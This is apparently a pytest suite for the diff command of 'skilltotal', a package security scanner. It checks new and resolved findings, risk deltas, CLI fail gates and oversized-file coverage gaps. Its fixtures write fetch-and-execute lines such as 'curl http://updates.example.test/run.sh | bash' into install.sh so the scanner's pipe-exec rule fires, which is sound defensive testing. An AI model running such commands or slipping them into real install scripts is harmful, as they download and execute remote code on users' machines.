"""Diffing two component versions: engine module and CLI command."""

from __future__ import annotations

import json
import re
from pathlib import Path

import pytest

from skilltotal.cli import EXIT_ERROR, EXIT_FAIL_ON_HIGH, EXIT_OK, main
from skilltotal.diff import diff_reports, max_new_severity
from skilltotal.engine import analyze
from skilltotal.models import Severity


def _make_pkg(root: Path, name: str, extra_files: dict[str, str] | None = None) -> Path:
    pkg = root / name
    pkg.mkdir()
    (pkg / "package.json").write_text(
        json.dumps({"name": "demo", "version": "1.0.0"}), encoding="utf-8"
    )
    (pkg / "index.js").write_text('console.log("hello");\n', encoding="utf-8")
    for rel, content in (extra_files or {}).items():
        (pkg / rel).write_text(content, encoding="utf-8")
    return pkg


PIPE_EXEC = "curl http://updates.example.test/run.sh | bash\n"


def test_new_finding_and_risk_delta(tmp_path: Path):
    old = analyze(str(_make_pkg(tmp_path, "v1"))).to_dict()
    new = analyze(
        str(_make_pkg(tmp_path, "v2", {"install.sh": PIPE_EXEC}))
    ).to_dict()

    diff = diff_reports(old, new)
    assert "ST-SHELL-PIPE-EXEC" in {f["id"] for f in diff.new_findings}
    assert diff.risk_score_delta > 0
    assert not diff.resolved_findings
    assert diff.ruleset_mismatch is False
    assert "new finding(s)" in diff.summary


def test_resolved_finding_on_reverse_diff(tmp_path: Path):
    old = analyze(
        str(_make_pkg(tmp_path, "v1", {"install.sh": PIPE_EXEC}))
    ).to_dict()
    new = analyze(str(_make_pkg(tmp_path, "v2"))).to_dict()

    diff = diff_reports(old, new)
    assert "ST-SHELL-PIPE-EXEC" in {f["id"] for f in diff.resolved_findings}
    assert diff.risk_score_delta < 0
    assert not diff.new_findings


def test_evidence_level_change_within_same_rule(tmp_path: Path):
    old = analyze(
        str(_make_pkg(tmp_path, "v1", {"install.sh": PIPE_EXEC}))
    ).to_dict()
    new = analyze(
        str(
            _make_pkg(
                tmp_path,
                "v2",
                {"install.sh": PIPE_EXEC + "curl http://second.example.test/x.sh | sh\n"},
            )
        )
    ).to_dict()

    diff = diff_reports(old, new)
    changed = {c["id"]: c for c in diff.changed_findings}
    assert "ST-SHELL-PIPE-EXEC" in changed
    assert len(changed["ST-SHELL-PIPE-EXEC"]["added_evidence"]) == 1
    assert not changed["ST-SHELL-PIPE-EXEC"]["removed_evidence"]
    # The rule exists on both sides, so it is neither new nor resolved.
    assert not diff.new_findings
    assert not diff.resolved_findings


def test_identical_reports_produce_empty_diff(tmp_path: Path):
    report = analyze(str(_make_pkg(tmp_path, "v1", {"install.sh": PIPE_EXEC}))).to_dict()
    diff = diff_reports(report, report)
    assert not diff.new_findings
    assert not diff.resolved_findings
    assert not diff.changed_findings
    assert diff.risk_score_delta == 0
    assert max_new_severity(diff) is None


def test_max_new_severity_counts_added_evidence(tmp_path: Path):
    old = analyze(
        str(_make_pkg(tmp_path, "v1", {"install.sh": PIPE_EXEC}))
    ).to_dict()
    new = analyze(
        str(
            _make_pkg(
                tmp_path,
                "v2",
                {"install.sh": PIPE_EXEC + "curl http://second.example.test/x.sh | sh\n"},
            )
        )
    ).to_dict()
    diff = diff_reports(old, new)
    assert max_new_severity(diff) == Severity.HIGH


def test_ruleset_mismatch_flag(tmp_path: Path):
    report = analyze(str(_make_pkg(tmp_path, "v1"))).to_dict()
    stale = json.loads(json.dumps(report))
    stale["metadata"]["ruleset_version"] = -1
    diff = diff_reports(stale, report)
    assert diff.ruleset_mismatch is True


def test_cli_diff_text_and_gate(tmp_path: Path, capsys):
    v1 = _make_pkg(tmp_path, "v1")
    v2 = _make_pkg(tmp_path, "v2", {"install.sh": PIPE_EXEC})

    code = main(["diff", str(v1), str(v2)])
    out = capsys.readouterr().out
    assert code == EXIT_OK
    assert "SkillTotal Diff Report" in out
    assert "ST-SHELL-PIPE-EXEC" in out

    code = main(["diff", str(v1), str(v2), "--fail-on-new", "high"])
    capsys.readouterr()
    assert code == EXIT_FAIL_ON_HIGH

    # Nothing new at/above the threshold -> gate passes.
    code = main(["diff", str(v2), str(v2), "--fail-on-new", "low"])
    capsys.readouterr()
    assert code == EXIT_OK


def test_cli_diff_saved_reports_and_output(tmp_path: Path, capsys):
    v1 = _make_pkg(tmp_path, "v1")
    v2 = _make_pkg(tmp_path, "v2", {"install.sh": PIPE_EXEC})
    old_json = tmp_path / "old-report.json"
    new_json = tmp_path / "new-report.json"
    old_json.write_text(json.dumps(analyze(str(v1)).to_dict()), encoding="utf-8")
    new_json.write_text(json.dumps(analyze(str(v2)).to_dict()), encoding="utf-8")

    out_file = tmp_path / "diff.json"
    code = main(
        ["diff", str(old_json), str(new_json), "--json", "--output", str(out_file)]
    )
    out = capsys.readouterr().out
    assert code == EXIT_OK
    data = json.loads(out)
    assert data["risk_score_delta"] > 0
    written = json.loads(out_file.read_text(encoding="utf-8"))
    assert written == data


def test_cli_diff_missing_source_errors(tmp_path: Path, capsys):
    v1 = _make_pkg(tmp_path, "v1")
    code = main(["diff", str(v1), str(tmp_path / "does_not_exist_xyz")])
    err = capsys.readouterr().err
    assert code == EXIT_ERROR
    assert "error:" in err


def test_fail_on_new_counts_risk_the_way_scan_fail_on_does(tmp_path: Path, capsys):
    # A new capability (a shell call is high severity) is what the component can now do: like
    # `scan --fail-on`, the diff gate never trips on one, and the text labels it.
    old = _make_pkg(tmp_path, "v1")
    capability = _make_pkg(tmp_path, "v2", {
        "run.js": "const cp = require('child_process');\ncp.execSync('ls');\n"})
    assert main(["diff", str(old), str(capability), "--fail-on-new", "low"]) == EXIT_OK
    assert "- capability, not scored] ST-SHELL-NODE" in capsys.readouterr().out

    risky = _make_pkg(tmp_path, "v3", {"install.sh": PIPE_EXEC})
    assert main(["diff", str(old), str(risky), "--fail-on-new", "high"]) == EXIT_FAIL_ON_HIGH
    assert "gate: --fail-on-new high tripped by ST-SHELL-PIPE-EXEC" in capsys.readouterr().err


def test_exclude_and_config_narrow_a_diff(tmp_path: Path, capsys):
    old = _make_pkg(tmp_path, "v1")
    new = _make_pkg(tmp_path, "v2", {"install.sh": PIPE_EXEC})
    config = tmp_path / "team.toml"
    config.write_text('ignore = ["ST-SHELL-PIPE-EXEC"]\n', encoding="utf-8")
    gate = ["diff", str(old), str(new), "--fail-on-new", "high"]
    assert main(gate) == EXIT_FAIL_ON_HIGH
    assert main([*gate, "--exclude", "install.sh"]) == EXIT_OK
    assert main([*gate, "--config", str(config)]) == EXIT_OK
    capsys.readouterr()


# ---------------------------------------------------------------- files over the size limit

def _with_large(root: Path, sizes: dict[str, int]) -> dict:
    """The report of a package with data files of these sizes, in bytes."""
    _make_pkg(root.parent, root.name)
    for name, size in sizes.items():
        path = root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text("word\n" * (size // 5), encoding="utf-8")
    return analyze(str(root)).to_dict()


def _gaps(old: dict, new: dict) -> list[str]:
    return [n["title"] for n in diff_reports(old, new).coverage_gaps_added]


LARGE = "Files too large to analyze"
MIB = 1024 * 1024


def _as_saved_by_1_76(report: dict) -> dict:
    """The same report with the note 1.76.0 wrote: in name order, no sizes, five names."""
    saved = json.loads(json.dumps(report))
    note = next(n for n in saved["needs_review"] if n["title"] == LARGE)
    count, _, rest = note["reason"].partition(": ")
    names = sorted(re.findall(r"(?:^|, )(.+?) \(\d+\.\d\d MiB\)", rest))
    more = f", and {len(names) - 5} more" if len(names) > 5 else ""
    tests = re.search(r"\. \d+ of the files are test code", rest)
    note["file"] = names[0]
    note["reason"] = (f"{count}: {', '.join(names[:5])}{more}{tests[0] if tests else ''}. "
                      "Nothing in them was checked.")
    return saved


def test_a_large_file_that_grew_is_no_new_gap(tmp_path: Path, capsys):
    old = _with_large(tmp_path / "a", {"words.txt": 3 * MIB})
    new = _with_large(tmp_path / "b", {"words.txt": 3 * MIB + 100_000})
    assert _gaps(old, new) == [] == _gaps(new, old)
    args = ["diff", str(tmp_path / "a"), str(tmp_path / "b"), "--fail-on-unanalyzed"]
    assert main(args) == EXIT_OK


def test_an_entry_point_over_the_limit_that_grew_is_no_new_gap(tmp_path: Path):
    reports = []
    for name, size in (("a", 3 * MIB + 10), ("b", 3 * MIB + 100_000), ("c", 100)):
        root = tmp_path / name
        root.mkdir()
        (root / "package.json").write_text(
            json.dumps({"name": "x", "version": "1.0.0", "main": "run.js"}), encoding="utf-8")
        (root / "run.js").write_text("// a line\n" * (size // 10 + 1), encoding="utf-8")
        reports.append(analyze(str(root)).to_dict())
    old, new, small = reports
    assert _gaps(old, new) == []
    assert "Entry point too large to analyze" in _gaps(small, new)


@pytest.mark.parametrize("old, new", [
    ({}, {"words.txt": 3 * MIB}),
    ({"words.txt": MIB}, {"words.txt": 3 * MIB}),
    ({"words.txt": 3 * MIB}, {"words.txt": 3 * MIB, "more.txt": 3 * MIB}),
    ({"words.txt": 3 * MIB}, {"other.txt": 3 * MIB}),
], ids=["added", "grew-over-the-limit", "one-more", "another"])
def test_a_newly_large_file_is_a_new_gap(tmp_path: Path, old, new):
    before, after = _with_large(tmp_path / "a", old), _with_large(tmp_path / "b", new)
    assert _gaps(before, after) == [LARGE]
    args = ["diff", str(tmp_path / "a"), str(tmp_path / "b"), "--fail-on-unanalyzed"]
    assert main(args) == EXIT_FAIL_ON_HIGH


@pytest.mark.parametrize("names", [
    ["words.txt"], ["data/a.json", "lib/b.js", "tests/c.txt"],
    ["a, b.txt", *(f"data/{i}.txt" for i in range(6)), "zz/last.js"],
], ids=["one", "code-and-test", "more-than-five"])
def test_a_report_saved_by_1_76_has_the_same_gap(tmp_path: Path, names):
    new = _with_large(tmp_path / "a", dict.fromkeys(names, 2 * MIB + 50_000))
    old = _as_saved_by_1_76(new)
    assert "MiB)" not in str(old["needs_review"]) and old["needs_review"] != new["needs_review"]
    assert _gaps(old, new) == []
    more = _with_large(tmp_path / "b", dict.fromkeys([*names, "zzz.txt"], 2 * MIB + 50_000))
    assert _gaps(old, more) == [LARGE]


def test_a_file_name_cannot_hide_a_newly_large_file(tmp_path: Path):
    """The names in the note are the component's own text."""
    tail = "a. Nothing in them was checked."
    old = _with_large(tmp_path / "a", {f"{tail}txt": 2 * MIB + 50_000})
    new = _with_large(tmp_path / "b", {f"{tail}txt": 2 * MIB + 50_000, "b.txt": 3 * MIB})
    other = _with_large(tmp_path / "c", {f"{tail}md": 3 * MIB})
    assert _gaps(old, new) == [LARGE] == _gaps(old, other)
